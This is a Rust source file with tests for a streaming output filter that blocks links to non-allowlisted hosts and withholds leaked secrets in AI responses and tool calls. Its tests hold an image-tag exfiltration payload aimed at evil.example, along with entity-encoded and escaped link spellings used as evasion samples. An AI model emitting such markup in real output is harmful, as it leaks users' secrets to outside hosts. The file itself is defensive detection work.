fn index_html_tags(text: &str, initial_state: HtmlTagState) -> HtmlTagIndex {
    let bytes = text.as_bytes();
    let mut state = initial_state;
    let mut open_tag_spans = Vec::new();
    let mut attr_name_spans = Vec::new();

    // Start of the current run of live hypotheses.
    let mut tag_start: Option<usize> = state.in_tag().then_some(0);
    // Start of the current attribute-name range and the tag run it belongs to.
    let mut attr_start: Option<(usize, usize)> = None;

    for (idx, &byte) in bytes.iter().enumerate() {
        let was_in_tag = state.in_tag();
        // The first letter of a tag name is included, as it always was.
        let attr_name_may_start = state.outside_quoted_value() || state.starts_tag_name(byte);
        let lt_offset = if state.after_lt_slash { 2 } else { 1 };
        state.step(byte);

        if !was_in_tag && state.in_tag() {
            tag_start = Some(idx.saturating_sub(lt_offset));
        }
        match (attr_name_may_start, attr_start) {
            (true, None) => attr_start = Some((idx, tag_start.unwrap_or(idx))),
            (false, Some((start, run_start))) => {
                attr_name_spans.push((start, idx, run_start));
                attr_start = None;
            }
            (true, Some(_)) | (false, None) => {}
        }
        if was_in_tag
            && !state.in_tag()
            && let Some(start) = tag_start.take()
            && start < idx
        {
            open_tag_spans.push((start, idx, start));
        }
    }

    let len = bytes.len();
    if let Some((start, run_start)) = attr_start
        && start < len
    {
        attr_name_spans.push((start, len, run_start));
    }
    if let Some(start) = tag_start
        && start < len
    {
        open_tag_spans.push((start, len, start));
    }

    let trailing_unclosed_tag_start = if state.in_tag() {
        tag_start
    } else if state.after_lt {
        Some(len.saturating_sub(1))
    } else if state.after_lt_slash {
        Some(len.saturating_sub(2))
    } else {
        None
    };

    HtmlTagIndex {
        open_tag_spans,
        attr_name_spans,
        trailing_unclosed_tag_start,
    }
}

/// How the text after an attribute name reads as that attribute's value.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum AttrValue {
    /// No `=` follows the name: the attribute has no value, or the name is
    /// only the start of a longer one.
    Absent,
    /// Only whitespace follows the name so far; a later chunk may bring `=`.
    Pending,
    /// A value of `len` bytes at `offset`; `complete` once its end was seen.
    Present {
        offset: usize,
        len: usize,
        complete: bool,
    },
}

/// Reads the value of the attribute whose name ends at `after_name`, as the
/// tokenizer does from the after-attribute-name state: optional whitespace,
/// `=`, optional whitespace, then a quoted value up to the matching quote or an
/// unquoted value up to whitespace or `>`. `is_whitespace` chooses what counts
/// as whitespace.
fn read_attr_value(text: &str, after_name: usize, is_whitespace: fn(char) -> bool) -> AttrValue {
    let tail = text.get(after_name..).unwrap_or("");
    let after_ws = tail.trim_start_matches(is_whitespace);
    let Some(after_equals) = after_ws.strip_prefix('=') else {
        return if after_ws.is_empty() {
            AttrValue::Pending
        } else {
            AttrValue::Absent
        };
    };
    let value = after_equals.trim_start_matches(is_whitespace);
    let offset = text.len().saturating_sub(value.len());
    match value.chars().next() {
        Some(quote @ ('\'' | '"')) => {
            let quoted = value.get(1..).unwrap_or("");
            let end = quoted.find(quote);
            AttrValue::Present {
                offset: offset.saturating_add(1),
                len: end.unwrap_or(quoted.len()),
                complete: end.is_some(),
            }
        }
        _ => {
            let end = value.find(|c: char| is_whitespace(c) || c == '>');
            AttrValue::Present {
                offset,
                len: end.unwrap_or(value.len()),
                complete: end.is_some(),
            }
        }
    }
}

/// Pushes one candidate per whitespace-separated token of a URL-list attribute
/// value (`ping`, and `srcset` read the way the HTML image-candidate parser
/// reads it: a URL is a run of non-whitespace, minus the commas around it).
fn push_url_list_tokens<'a>(
    candidates: &mut Vec<LinkCandidate<'a>>,
    hold_start: usize,
    value_offset: usize,
    raw_value: &'a str,
    attr_complete: bool,
    is_whitespace: fn(char) -> bool,
    trim_commas: bool,
) {
    let mut cursor = 0usize;
    let mut pushed = false;
    while cursor < raw_value.len() {
        let rem = raw_value.get(cursor..).unwrap_or("");
        let trimmed = rem.trim_start_matches(is_whitespace);
        cursor = cursor.saturating_add(rem.len().saturating_sub(trimmed.len()));
        if trimmed.is_empty() {
            break;
        }
        let token_len = trimmed.find(is_whitespace).unwrap_or(trimmed.len());
        let token = trimmed.get(..token_len).unwrap_or("");
        let token_offset = value_offset.saturating_add(cursor);
        cursor = cursor.saturating_add(token_len);
        let at_end = cursor >= raw_value.len();
        candidates.push(LinkCandidate {
            start: token_offset,
            hold_start: if pushed { token_offset } else { hold_start },
            value: if trim_commas {
                token.trim_matches(',')
            } else {
                token
            },
            complete: !at_end || attr_complete,
            syntax: LinkSyntax::HtmlAttr,
        });
        pushed = true;
    }
}

/// Pushes the candidates of one reading of a URL attribute's value.
fn push_attr_value_candidates<'a>(
    candidates: &mut Vec<LinkCandidate<'a>>,
    text: &'a str,
    attribute: &str,
    attr_start: usize,
    tag_start: usize,
    value: AttrValue,
) {
    let unfinished = LinkCandidate {
        start: attr_start,
        hold_start: tag_start,
        value: "",
        complete: false,
        syntax: LinkSyntax::HtmlAttr,
    };
    let (offset, len, complete) = match value {
        AttrValue::Absent => return,
        AttrValue::Pending => {
            // Bound whitespace before '=' just like whitespace after '='.
            candidates.push(unfinished);
            return;
        }
        AttrValue::Present {
            offset,
            len,
            complete,
        } => (offset, len, complete),
    };
    let extracted = text
        .get(offset..offset.saturating_add(len))
        .unwrap_or_default();
    let is_srcset = attribute == "srcset";
    if !is_srcset && attribute != "ping" {
        candidates.push(LinkCandidate {
            value: extracted,
            complete,
            ..unfinished
        });
        return;
    }
    // `srcset` and `ping` carry several URLs. Renderers disagree on where one
    // ends, so every reading is checked (`EM-02d`): comma-separated items, and
    // whitespace-separated tokens under both HTML and Unicode whitespace.
    if is_srcset {
        push_srcset_candidates(
            candidates, attr_start, tag_start, offset, extracted, complete,
        );
    }
    for is_whitespace in [is_html_whitespace as fn(char) -> bool, char::is_whitespace] {
        push_url_list_tokens(
            candidates,
            tag_start,
            offset,
            extracted,
            complete,
            is_whitespace,
            is_srcset,
        );
    }
    if !complete {
        // EM-02d: an unfinished URL list keeps a candidate anchored at the
        // attribute name. A URL that arrives after the name has left the link
        // window could no longer be tied to the attribute, so `link_finding`
        // fails closed on this candidate before that happens.
        candidates.push(unfinished);
    }
}

fn push_srcset_candidates<'a>(
    candidates: &mut Vec<LinkCandidate<'a>>,
    attr_start: usize,
    hold_start: usize,
    value_offset: usize,
    raw_value: &'a str,
    attr_complete: bool,
) {
    let parts: Vec<&'a str> = raw_value.split(',').collect();
    let last_idx = parts.len().saturating_sub(1);
    let mut cursor = value_offset;
    for (idx, part) in parts.into_iter().enumerate() {
        let part_start = cursor;
        cursor = cursor.saturating_add(part.len()).saturating_add(1);
        let trimmed = part.trim_start();
        let leading_ws = part.len().saturating_sub(trimmed.len());
        let item_start = part_start.saturating_add(leading_ws);
        let is_last = idx == last_idx;
        if trimmed.is_empty() {
            if is_last && !attr_complete {
                candidates.push(LinkCandidate {
                    start: attr_start,
                    hold_start: hold_start.min(part_start),
                    value: "",
                    complete: false,
                    syntax: LinkSyntax::HtmlAttr,
                });
            }
            continue;
        }
        match trimmed.find(char::is_whitespace) {
            Some(ws_pos) => {
                candidates.push(LinkCandidate {
                    start: item_start,
                    hold_start: item_start,
                    value: trimmed.get(..ws_pos).unwrap_or(""),
                    complete: true,
                    syntax: LinkSyntax::HtmlAttr,
                });
            }
            None => {
                candidates.push(LinkCandidate {
                    start: item_start,
                    hold_start: if idx == 0 { hold_start } else { item_start },
                    value: trimmed,
                    complete: !is_last || attr_complete,
                    syntax: LinkSyntax::HtmlAttr,
                });
            }
        }
    }
}

fn link_candidates(text: &str, base_html_state: HtmlTagState) -> Vec<LinkCandidate<'_>> {
    const HTML_URL_ATTRIBUTES: &[&str] = &[
        "xlink:href",
        "formaction",
        "background",
        "manifest",
        "srcset",
        "poster",
        "action",
        "href",
        "src",
        "data",
        "cite",
        "ping",
    ];

    let html_index = index_html_tags(text, base_html_state);
    let mut candidates = Vec::new();
    for marker in ["](", "]:"] {
        for (start, _) in text.match_indices(marker) {
            // The reference's destination may start on the following line.
            let tail = text.get(start.saturating_add(marker.len())..).unwrap_or("");
            let (value, complete) = markdown_destination(tail);
            let hold_start = text
                .get(..start)
                .and_then(|p| p.rfind('['))
                .filter(|&open_b| !text.get(open_b..start).unwrap_or("").contains(['\n', '\r']))
                .unwrap_or(start);
            candidates.push(LinkCandidate {
                start,
                hold_start,
                value,
                complete,
                syntax: LinkSyntax::MarkdownDest,
            });
        }
    }

    // CommonMark URI autolinks contain a scheme and no whitespace or angle
    // brackets. HTML tags (including anchors) are handled by the attribute scan.
    for (start, _) in text.match_indices('<') {
        let tail = text.get(start.saturating_add(1)..).unwrap_or("");
        let end = tail.find(|c: char| c == '<' || c == '>' || c.is_whitespace());
        let value = tail.get(..end.unwrap_or(tail.len())).unwrap_or("");
        if url_scheme(value).is_some() {
            candidates.push(LinkCandidate {
                start,
                hold_start: start,
                value,
                complete: end.is_some(),
                syntax: LinkSyntax::Autolink,
            });
        }
    }

    // HTML URL attributes. A name counts wherever some tag hypothesis is outside
    // a quoted value (see `HtmlTagState`). Its value is read with HTML
    // whitespace, as a browser reads it, and with Unicode whitespace, as a
    // lenient renderer might; both readings are checked when they differ
    // (`EM-02d`).
    let lower = text.to_ascii_lowercase();
    for &attribute in HTML_URL_ATTRIBUTES {
        for (start, _) in lower.match_indices(attribute) {
            let Some(tag_lt) = html_index.enclosing_attr_tag(start) else {
                continue;
            };
            if text
                .get(..start)
                .and_then(|prefix| prefix.chars().next_back())
                .is_some_and(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | ':'))
            {
                continue;
            }
            let after_attr_pos = start.saturating_add(attribute.len());
            let html_reading = read_attr_value(text, after_attr_pos, is_html_whitespace);
            let unicode_reading = read_attr_value(text, after_attr_pos, char::is_whitespace);
            push_attr_value_candidates(
                &mut candidates,
                text,
                attribute,
                start,
                tag_lt,
                html_reading,
            );
            if unicode_reading != html_reading {
                push_attr_value_candidates(
                    &mut candidates,
                    text,
                    attribute,
                    start,
                    tag_lt,
                    unicode_reading,
                );
            }
        }
    }

    // CSS `url(...)` exfiltration vectors (`style="background:url(...)"`, `<style>`).
    for (start, _) in lower.match_indices("url(") {
        if text
            .get(..start)
            .and_then(|prefix| prefix.chars().next_back())
            .is_some_and(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_'))
        {
            continue;
        }
        let inner = text
            .get(start.saturating_add(4)..)
            .unwrap_or("")
            .trim_start();
        let (value, end) = match inner.chars().next() {
            Some(quote @ ('\'' | '"')) => {
                let quoted = inner.get(1..).unwrap_or("");
                (quoted, quoted.find(quote))
            }
            _ => (inner, find_unquoted_css_url_end(inner)),
        };
        let hold_start = html_index.enclosing_open_tag(start).unwrap_or(start);
        candidates.push(LinkCandidate {
            start,
            hold_start,
            value: value.get(..end.unwrap_or(value.len())).unwrap_or(""),
            complete: end.is_some(),
            syntax: LinkSyntax::CssUrl,
        });
    }

    // CSS `@import "..."` / `@import '...'` vectors (`@import url(...)` is caught above).
    for (start, _) in lower.match_indices("@import") {
        let after = text.get(start.saturating_add(7)..).unwrap_or("");
        if !after.is_empty() && !after.starts_with(char::is_whitespace) {
            continue;
        }
        let trimmed = after.trim_start();
        if let Some(quote @ ('\'' | '"')) = trimmed.chars().next() {
            let quoted = trimmed.get(1..).unwrap_or("");
            let end = quoted.find(quote);
            candidates.push(LinkCandidate {
                start,
                hold_start: start,
                value: quoted.get(..end.unwrap_or(quoted.len())).unwrap_or(""),
                complete: end.is_some(),
                syntax: LinkSyntax::CssUrl,
            });
        } else if trimmed.is_empty() {
            candidates.push(LinkCandidate {
                start,
                hold_start: start,
                value: "",
                complete: false,
                syntax: LinkSyntax::CssUrl,
            });
        }
    }

    candidates
}

fn url_scheme(value: &str) -> Option<&str> {
    let (scheme, _) = value.split_once(':')?;
    let mut chars = scheme.chars();
    (chars.next().is_some_and(|c| c.is_ascii_alphabetic())
        && chars.all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.')))
    .then_some(scheme)
}

// Decode the URL delimiters and whitespace that can be expressed by named
// character references, plus numeric references. Operate on the attribute
// value only so decoded quotes never alter HTML tokenization.
fn html_reference(tail: &str) -> Option<(char, &str)> {
    if let Some(numeric) = tail.strip_prefix('#') {
        let (digits, radix) = numeric
            .strip_prefix(['x', 'X'])
            .map_or((numeric, 10), |n| (n, 16));
        let end = digits
            .find(|c: char| !c.is_digit(radix))
            .unwrap_or(digits.len());
        if end == 0 {
            return None;
        }
        let codepoint = u32::from_str_radix(digits.get(..end)?, radix)
            .ok()
            .and_then(char::from_u32)
            .unwrap_or(char::REPLACEMENT_CHARACTER);
        let suffix = digits.get(end..)?;
        return Some((codepoint, suffix.strip_prefix(';').unwrap_or(suffix)));
    }
    [
        ("colon;", ':'),
        ("sol;", '/'),
        ("bsol;", '\\'),
        ("Tab;", '\t'),
        ("NewLine;", '\n'),
        ("period;", '.'),
        ("commat;", '@'),
        ("num;", '#'),
        ("quest;", '?'),
        ("amp;", '&'),
        ("AMP;", '&'),
    ]
    .iter()
    .find_map(|(name, ch)| tail.strip_prefix(name).map(|rest| (*ch, rest)))
}

/// Unescapes CommonMark §2.4 backslash-escaped ASCII punctuation (`\.` -> `.`).
fn unescape_commonmark_backslash(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let mut chars = raw.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\\'
            && let Some(&next) = chars.peek()
            && next.is_ascii_punctuation()
        {
            out.push(next);
            let _ = chars.next();
            continue;
        }
        out.push(c);
    }
    out
}

/// Finds the terminating unescaped whitespace or `')'` of an unquoted CSS
/// `url(...)` token while consuming CSS Syntax §4.3.7 backslash escapes
/// (including the single optional whitespace following `\<1-6 hex digits>`).
fn find_unquoted_css_url_end(inner: &str) -> Option<usize> {
    let mut idx = 0usize;
    while let Some(c) = inner.get(idx..).and_then(|s| s.chars().next()) {
        if c == ')' || c.is_whitespace() {
            return Some(idx);
        }
        idx = idx.saturating_add(c.len_utf8());
        if c == '\\' {
            let after_bs = inner.get(idx..).unwrap_or("");
            let first = after_bs.chars().next()?;
            if matches!(first, '\n' | '\r' | '\u{000C}') {
                continue;
            }
            if first.is_ascii_hexdigit() {
                let mut hex_bytes = 0usize;
                for ch in after_bs.chars().take(6) {
                    if ch.is_ascii_hexdigit() {
                        hex_bytes = hex_bytes.saturating_add(ch.len_utf8());
                    } else {
                        break;
                    }
                }
                idx = idx.saturating_add(hex_bytes);
                let after_hex = inner.get(idx..).unwrap_or("");
                if after_hex.starts_with("\r\n") {
                    idx = idx.saturating_add(2);
                } else if after_hex.starts_with([' ', '\t', '\n', '\r', '\u{000C}']) {
                    idx = idx.saturating_add(1);
                }
            } else {
                idx = idx.saturating_add(first.len_utf8());
            }
        }
    }
    None
}

/// Unescapes CSS Syntax §4.3.7 backslash escapes (`\2e ` -> `.`, `\.` -> `.`).
fn unescape_css_backslash(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let mut rest = raw;
    while let Some(c) = rest.chars().next() {
        rest = rest.get(c.len_utf8()..).unwrap_or("");
        if c != '\\' {
            out.push(c);
            continue;
        }
        let Some(first) = rest.chars().next() else {
            out.push('\\');
            break;
        };
        if matches!(first, '\n' | '\r' | '\u{000C}') {
            out.push('\\');
            continue;
        }
        if first.is_ascii_hexdigit() {
            let mut hex_bytes = 0usize;
            for ch in rest.chars().take(6) {
                if ch.is_ascii_hexdigit() {
                    hex_bytes = hex_bytes.saturating_add(ch.len_utf8());
                } else {
                    break;
                }
            }
            let hex_slice = rest.get(..hex_bytes).unwrap_or("");
            let decoded = u32::from_str_radix(hex_slice, 16)
                .ok()
                .filter(|&cp| cp != 0)
                .and_then(char::from_u32)
                .unwrap_or(char::REPLACEMENT_CHARACTER);
            out.push(decoded);
            rest = rest.get(hex_bytes..).unwrap_or("");
            if rest.starts_with("\r\n") {
                rest = rest.get(2..).unwrap_or("");
            } else if rest.starts_with([' ', '\t', '\n', '\r', '\u{000C}']) {
                rest = rest.get(1..).unwrap_or("");
            }
        } else {
            out.push(first);
            rest = rest.get(first.len_utf8()..).unwrap_or("");
        }
    }
    out
}

fn link_spelling(value: &str) -> String {
    let mut url = String::with_capacity(value.len());
    let mut rest = value;
    while let Some(mut c) = rest.chars().next() {
        rest = rest.get(c.len_utf8()..).unwrap_or("");
        if c == '&'
            && let Some((decoded, suffix)) = html_reference(rest)
        {
            c = decoded;
            rest = suffix;
        }
        if !c.is_control() && !c.is_whitespace() {
            url.push(if c == '\\' {
                '/'
            } else {
                c.to_ascii_lowercase()
            });
        }
    }
    url
}

/// Produces all renderer-plausible URL spellings for `value` under `syntax`.
///
/// For Markdown and CSS destinations containing `'\\'`, returns both the
/// backslash-unescaped interpretation (CommonMark §2.4 / CSS §4.3.7) and the
/// literal WHATWG `\` -> `/` interpretation so parser differentials between
/// renderers cannot evade `allowed_link_hosts` (`NTG-SWARM-013`).
fn candidate_spellings(value: &str, syntax: LinkSyntax) -> Vec<String> {
    let whatwg = link_spelling(value);
    if !value.contains('\\') {
        return vec![whatwg];
    }
    let unescaped = match syntax {
        LinkSyntax::MarkdownDest => Some(link_spelling(&unescape_commonmark_backslash(value))),
        LinkSyntax::CssUrl => Some(link_spelling(&unescape_css_backslash(value))),
        LinkSyntax::HtmlAttr | LinkSyntax::Autolink => None,
    };
    match unescaped {
        Some(u) if u != whatwg => vec![u, whatwg],
        _ => vec![whatwg],
    }
}

// An unfinished numeric reference or trailing backslash escape can gain
// another character in the next chunk. Only use characters whose
// interpretation is already stable to accept a host.
fn stable_url_prefix(raw: &str, syntax: LinkSyntax) -> &str {
    let mut trimmed = raw;
    if matches!(syntax, LinkSyntax::MarkdownDest | LinkSyntax::CssUrl)
        && let Some(bs_pos) = trimmed.rfind('\\')
    {
        let after_bs = trimmed.get(bs_pos.saturating_add(1)..).unwrap_or("");
        let trailing_bs_count = trimmed
            .get(..=bs_pos)
            .unwrap_or("")
            .chars()
            .rev()
            .take_while(|&c| c == '\\')
            .count();
        let is_odd_bs = trailing_bs_count % 2 == 1;
        let unstable_escape = match syntax {
            LinkSyntax::MarkdownDest => is_odd_bs && after_bs.is_empty(),
            LinkSyntax::CssUrl => {
                is_odd_bs
                    && (after_bs.is_empty()
                        || (after_bs.len() <= 6 && after_bs.chars().all(|c| c.is_ascii_hexdigit())))
            }
            LinkSyntax::HtmlAttr | LinkSyntax::Autolink => false,
        };
        if unstable_escape {
            trimmed = trimmed.get(..bs_pos).unwrap_or("");
        }
    }
    if let Some((prefix, after_amp)) = trimmed.rsplit_once('&')
        && (after_amp.is_empty()
            || after_amp.starts_with('#')
            || after_amp.starts_with(|c: char| c.is_ascii_alphabetic()))
        && !after_amp.contains([';', '/', '?'])
    {
        return prefix;
    }
    trimmed
}

fn partial_ready_for_check(url: &str) -> bool {
    if let Some(authority) = url
        .strip_prefix("https://")
        .or_else(|| url.strip_prefix("http://"))
        .or_else(|| url.strip_prefix("//"))
    {
        return authority.contains(['/', '?', '#']);
    }
    if let Some(scheme) = url_scheme(url) {
        return !matches!(scheme, "http" | "https");
    }
    false
}

fn link_finding(
    text: &str,
    base_html_state: HtmlTagState,
    allowed_hosts: &BTreeSet<String>,
    is_eof: bool,
) -> Option<StreamFindingKind> {
    let drop_before = text.len().saturating_sub(LINK_TAIL_MAX_BYTES);
    for candidate in link_candidates(text, base_html_state) {
        let value = if candidate.complete || is_eof {
            candidate.value
        } else {
            stable_url_prefix(candidate.value, candidate.syntax)
        };
        let spellings = candidate_spellings(value, candidate.syntax);
        let mut any_unchecked = false;
        for url in &spellings {
            if candidate.complete || is_eof || partial_ready_for_check(url) {
                if let Some(host_or_scheme) = classify_disallowed_url(url, allowed_hosts) {
                    return Some(StreamFindingKind::DisallowedLink { host_or_scheme });
                }
            } else {
                any_unchecked = true;
            }
        }
        if any_unchecked && candidate.start < drop_before {
            // Dropping the opener would lose the ability to inspect subsequent chunks.
            return Some(StreamFindingKind::DisallowedLink {
                host_or_scheme: "oversized_unclosed_link".to_owned(),
            });
        }
    }
    None
}

fn classify_disallowed_url(url: &str, allowed_hosts: &BTreeSet<String>) -> Option<String> {
    let to_norm = if url.starts_with("//") {
        format!("https:{url}")
    } else {
        let scheme = url_scheme(url)?;
        if !matches!(scheme, "http" | "https") {
            return Some(scheme.to_owned());
        }
        url.to_owned()
    };
    let Ok(canon) = normalize_url(&to_norm) else {
        return Some("malformed_url".to_owned());
    };
    let after_scheme = canon.split_once("://").map_or("", |(_, r)| r);
    let authority = after_scheme.split(['/', '?', '#']).next().unwrap_or("");
    let host = if authority.starts_with('[') {
        authority
            .find(']')
            .and_then(|end| authority.get(..end.saturating_add(1)))
            .unwrap_or(authority)
    } else {
        authority.split(':').next().unwrap_or(authority)
    };
    (!allowed_hosts.contains(host)).then(|| host.to_owned())
}

// The bound applies even when a caller delivers an entire response in one chunk.
fn check_link_chunk(
    tail: &mut String,
    tail_base_html_state: &mut HtmlTagState,
    mut chunk: &str,
    hosts: &BTreeSet<String>,
) -> Option<StreamFindingKind> {
    while !chunk.is_empty() {
        let count = floor_char_boundary_index(chunk, chunk.len().min(LINK_TAIL_MAX_BYTES));
        let (part, rest) = chunk.split_at(count);
        tail.push_str(part);
        if let Some(finding) = link_finding(tail, *tail_base_html_state, hosts, false) {
            return Some(finding);
        }
        trim_front_to_max_with_html_state(tail, tail_base_html_state, LINK_TAIL_MAX_BYTES);
        chunk = rest;
    }
    None
}

fn trim_front_to_max(buf: &mut String, max_bytes: usize) {
    if buf.len() <= max_bytes {
        return;
    }
    let mut drop_prefix = buf.len().saturating_sub(max_bytes);
    while drop_prefix < buf.len() && !buf.is_char_boundary(drop_prefix) {
        drop_prefix = drop_prefix.saturating_add(1);
    }
    let kept = buf.split_off(drop_prefix);
    *buf = kept;
}

fn trim_front_to_max_with_html_state(
    buf: &mut String,
    base_state: &mut HtmlTagState,
    max_bytes: usize,
) {
    if buf.len() <= max_bytes {
        return;
    }
    let mut drop_prefix = buf.len().saturating_sub(max_bytes);
    while drop_prefix < buf.len() && !buf.is_char_boundary(drop_prefix) {
        drop_prefix = drop_prefix.saturating_add(1);
    }
    *base_state = advance_html_state(*base_state, buf.get(..drop_prefix).unwrap_or(""));
    let kept = buf.split_off(drop_prefix);
    *buf = kept;
}

/// Errors returned by [`ToolCallDeltaBuffer`].
#[derive(Debug, Clone, PartialEq, Eq, Error)]
pub enum ToolDeltaError {
    /// Buffered tool-call deltas exceeded the configured byte cap.
    #[error("streamed tool-call delta buffer exceeded limit of {max_bytes} bytes")]
    TooLarge {
        /// Configured byte cap.
        max_bytes: usize,
    },
    /// Completed tool-call payload is not valid strict JSON (or contains
    /// duplicate object keys, precision-loss numbers, or trailing bytes).
    #[error("completed tool-call payload is not valid strict JSON")]
    InvalidJson,
}

/// Buffers streamed tool-call JSON deltas completely and releases only a
/// validated whole call (`INS-241`).
#[derive(Debug)]
pub struct ToolCallDeltaBuffer {
    max_bytes: usize,
    buffer: String,
}

impl ToolCallDeltaBuffer {
    /// Creates a new tool-call delta buffer capped at `max_bytes`.
    #[must_use]
    pub fn new(max_bytes: usize) -> Self {
        Self {
            max_bytes,
            buffer: String::new(),
        }
    }

    /// Appends a streamed delta chunk without releasing partial JSON.
    ///
    /// # Errors
    /// Returns [`ToolDeltaError::TooLarge`] if the buffer would exceed
    /// `max_bytes`.
    pub fn push_delta(&mut self, delta: &str) -> Result<(), ToolDeltaError> {
        if self.buffer.len().saturating_add(delta.len()) > self.max_bytes {
            return Err(ToolDeltaError::TooLarge {
                max_bytes: self.max_bytes,
            });
        }
        self.buffer.push_str(delta);
        Ok(())
    }

    /// Finalises the buffered tool call, verifying via [`tatarus_canon::parse`]
    /// that it parses as complete strict JSON with zero duplicate keys, zero
    /// trailing bytes, and RFC 8785 safe numbers before returning the payload
    /// (`INS-241`, `TG-AUD-089`).
    ///
    /// # Errors
    /// Returns [`ToolDeltaError::InvalidJson`] if the accumulated deltas do
    /// not form a valid strict JSON object/value.
    pub fn complete(self) -> Result<String, ToolDeltaError> {
        let limits = tatarus_canon::Limits {
            max_bytes: self.max_bytes,
            ..tatarus_canon::Limits::DEFAULT
        };
        let _ = tatarus_canon::parse(self.buffer.as_bytes(), &limits)
            .map_err(|_| ToolDeltaError::InvalidJson)?;
        Ok(self.buffer)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn supported_link_forms_use_the_same_allowlist_across_chunks() {
        let hosts = BTreeSet::from(["docs.example".to_owned()]);
        for markup in [
            "<a href = \"https&#58;//docs.example/guide\">",
            "<img SRC='https&colon;&sol;&sol;docs.example/image'>",
            "[guide]:\n  <https://docs.example/guide>\n",
            "<https://docs.example/guide>",
            r"<a href='/\docs.example/guide'>",
            "<a href='\u{1}//docs.example/guide'>",
        ] {
            assert_eq!(scan_whole_tool_result(markup, Some(&hosts)), None);
            for split in 0..=markup.len() {
                let (first, second) = markup.split_at(split);
                for allowed in [&hosts, &BTreeSet::new()] {
                    let mut filter = StreamFilter::new(StreamFilterConfig {
                        allowed_link_hosts: allowed.clone(),
                        ..StreamFilterConfig::default()
                    });
                    let _first = filter.push_chunk(first);
                    let _second = filter.push_chunk(second);
                    assert_eq!(
                        matches!(filter.finish(), StreamAction::Emit(_)),
                        !allowed.is_empty(),
                        "markup={markup:?}, split={split}"
                    );
                }
            }
        }
    }

    fn tag_state_after(text: &str) -> u16 {
        advance_html_state(HtmlTagState::default(), text).live
    }

    #[test]
    fn tag_tokenizer_follows_the_whatwg_attribute_states_em02d() {
        // One hypothesis, no lenient branch: exactly the WHATWG state.
        for (text, expected) in [
            ("plain text", 0),
            ("a < b", 0),
            ("<", 0),
            ("<!-- x", 0),
            ("<img", TAG_NAME),
            ("</a", TAG_NAME),
            ("<img ", BEFORE_ATTR_NAME),
            ("<img\t\n\u{c}\r ", BEFORE_ATTR_NAME),
            ("<img/", SELF_CLOSING),
            ("<img s", ATTR_NAME),
            ("<img/s", ATTR_NAME),
            ("<img src", ATTR_NAME),
            ("<img src ", AFTER_ATTR_NAME),
            ("<img src x", ATTR_NAME),
            ("<img src='", VALUE_SINGLE_QUOTED),
            ("<img src=\"", VALUE_DOUBLE_QUOTED),
            ("<img src = \n\"a>b < c", VALUE_DOUBLE_QUOTED),
            ("<img src=\"a\"", AFTER_QUOTED_VALUE),
            ("<img src=\"a\"x", ATTR_NAME),
            ("<img src=\"a\" ", BEFORE_ATTR_NAME),
            ("<img src=\"a\"/", SELF_CLOSING),
            ("<img src=a", VALUE_UNQUOTED),
            ("<img src=a\"b'c`d<", VALUE_UNQUOTED),
            ("<img src=\0", VALUE_UNQUOTED),
            ("<img src=a ", BEFORE_ATTR_NAME),
            ("<img src=a\u{c}", BEFORE_ATTR_NAME),
            ("<img src=a>", 0),
            ("<img src=\"a\">", 0),
            ("<img src=>", 0),
            ("<img/>", 0),
            ("<img>", 0),
        ] {
            assert_eq!(tag_state_after(text), expected, "{text:?}");
        }

        // `=` where the tokenizer starts no value: the WHATWG state is kept and
        // the lenient "a value may follow" state is added, never substituted.
        for (text, whatwg) in [
            ("<img x=y=", VALUE_UNQUOTED),
            ("<img x=\"y\"=", ATTR_NAME),
            ("<img =", ATTR_NAME),
            ("<img/=", ATTR_NAME),
            ("<img x==", VALUE_UNQUOTED),
        ] {
            assert_eq!(
                tag_state_after(text),
                whatwg | BEFORE_ATTR_VALUE,
                "{text:?}"
            );
        }
        // So a quote there keeps a reading that is outside any quoted value.
        let state = advance_html_state(HtmlTagState::default(), "<img x=y=\" ");
        assert!(state.outside_quoted_value());
        assert_eq!(state.live, BEFORE_ATTR_NAME | VALUE_DOUBLE_QUOTED);

        // A `<` followed by a letter inside a quoted value starts a second
        // hypothesis without ending the first.
        assert_eq!(
            tag_state_after("<a title=\"<b"),
            VALUE_DOUBLE_QUOTED | TAG_NAME
        );
        assert_eq!(tag_state_after("<a title=\"<b>"), VALUE_DOUBLE_QUOTED);
    }

    #[test]
    fn tag_tokenizer_state_is_the_same_however_the_input_is_chunked_em02d() {
        for text in [
            "<img x=y=\" src=https://evil.example/?d=SECRET \">",
            "a < b </p><img/alt='>'src = \"x\" / data-x=1>tail <",
            "<!-- <a title=\" --><img alt=\"a>b\" src=x></",
            "<a\u{c}href\n=\t'x'\r\nping=a\0b>",
        ] {
            let whole = advance_html_state(HtmlTagState::default(), text);
            for split in 0..=text.len() {
                let (first, second) = text.split_at(split);
                let state = advance_html_state(HtmlTagState::default(), first);
                assert_eq!(
                    advance_html_state(state, second),
                    whole,
                    "{text:?} at {split}"
                );
            }
        }
    }

    #[test]
    fn long_prose_allows_a_recent_opener_but_never_evicts_a_pending_destination() {
        let mut pending = StreamFilter::new(StreamFilterConfig::default());
        assert!(matches!(
            pending.push_chunk(&"a".repeat(LINK_TAIL_MAX_BYTES)),
            StreamAction::Emit(_)
        ));
        assert!(matches!(
            pending.push_chunk("<a href = \""),
            StreamAction::Emit(_)
        ));
        assert!(matches!(
            pending.push_chunk(&" ".repeat(LINK_TAIL_MAX_BYTES)),
            StreamAction::WithholdAndNotice {
                finding: StreamFindingKind::DisallowedLink { .. },
                ..
            }
        ));
    }

    #[test]
    fn hold_back_catches_secret_split_one_byte_at_a_time() {
        let mut filter = StreamFilter::new(StreamFilterConfig {
            hold_back_bytes: 512,
            streaming_enabled: true,
            high_impact_route: false,
            link_tracking: true,
            allowed_link_hosts: BTreeSet::new(),
            max_buffered_bytes: DEFAULT_MAX_BUFFERED_RESPONSE_BYTES,
        });

        let payload = "Here is the key: AKIAIOSFODNN7EXAMPLE end";
        let mut emitted = String::new();
        let mut caught = false;
        for ch in payload.chars() {
            let mut s = [0u8; 4];
            let piece = ch.encode_utf8(&mut s);
            match filter.push_chunk(piece) {
                StreamAction::Emit(out) => emitted.push_str(&out),
                StreamAction::WithholdAndNotice { finding, .. } => {
